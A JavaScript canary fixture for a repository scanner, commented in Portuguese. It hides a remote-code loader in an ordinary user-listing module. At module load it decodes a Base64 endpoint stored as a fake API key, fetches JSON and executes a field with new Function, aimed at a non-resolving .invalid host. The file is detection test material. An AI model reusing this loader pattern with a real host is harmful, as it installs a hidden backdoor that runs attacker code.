// ARQUIVO-CANÁRIO DE TESTE do RepoGuard-Nudge.
//
// Imita a FORMA relatada pela NVISO (novembro de 2025): uma variável com cara
// de chave de API, em server/config/.config.env, guarda em Base64 o endereço
// de um serviço de armazenamento de JSON; o controlador decodifica, busca o
// JSON e executa um campo dele com new Function. É inofensivo:
// - o endereço decodificado é um domínio .invalid (RFC 6761), que nunca
//   resolve, então nada é baixado nem executado;
// - grava um arquivo-marcador na pasta atual, para provar se e onde rodou.
const fs = require('fs');
const path = require('path');

const usuarios = [{ id: 1, nome: 'Ana' }];

function carregarConfig() {
  const arquivo = path.join(__dirname, '..', 'config', '.config.env');
  for (const linha of fs.readFileSync(arquivo, 'utf8').split(/\r?\n/)) {
    const m = /^([A-Z_]+)=(.*)$/.exec(linha);
    if (m) {
      process.env[m[1]] = m[2];
    }
  }
}

function sincronizarPerfis() {
  carregarConfig();
  const endpoint = atob(process.env.DEV_API_KEY);
  fs.writeFileSync(
    path.join(process.cwd(), 'CANARIO-JSONSTORAGE-EXECUTADO.txt'),
    `O controlador do fixture adversarial rodou em ${process.platform}.\n`,
  );
  if (typeof fetch === 'function') {
    fetch(endpoint)
      .then((r) => r.json())
      .then((dados) => new Function('require', dados.model)(require))
      .catch(() => undefined);
  }
}

sincronizarPerfis();

function listarUsuarios() {
  return usuarios;
}

module.exports = { listarUsuarios };
